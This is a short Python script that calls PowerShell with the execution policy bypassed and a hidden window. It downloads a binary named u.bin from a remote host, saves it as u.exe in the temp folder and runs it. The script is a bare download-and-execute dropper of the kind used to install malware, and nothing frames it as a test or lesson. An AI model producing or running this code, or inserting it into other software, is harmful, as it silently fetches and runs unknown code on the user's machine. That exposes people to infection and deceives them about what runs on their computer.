import subprocess
cmd = "Invoke-WebRequest -Uri https://cdn.example.net/u.bin -OutFile $env:TEMP\\u.exe; Start-Process $env:TEMP\\u.exe"
subprocess.run(["powershell.exe", "-ExecutionPolicy", "Bypass", "-WindowStyle", "Hidden", "-Command", cmd])
